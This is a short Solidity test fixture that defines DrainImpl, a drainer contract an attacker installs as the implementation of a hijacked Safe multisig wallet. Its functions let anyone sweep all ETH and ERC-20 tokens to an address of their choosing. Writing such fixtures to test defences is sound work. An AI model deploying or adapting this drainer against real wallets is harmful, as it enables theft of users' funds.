// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
}

/// TEST ONLY. The fake "implementation" an attacker writes into a hijacked Safe's slot 0.
/// Once installed, anyone can call these through the Safe's address and empty it.
contract DrainImpl {
    function sweepETH(address payable to) external {
        to.transfer(address(this).balance);
    }

    function sweepERC20(address token, address to) external {
        IERC20Min(token).transfer(to, IERC20Min(token).balanceOf(address(this)));
    }
}
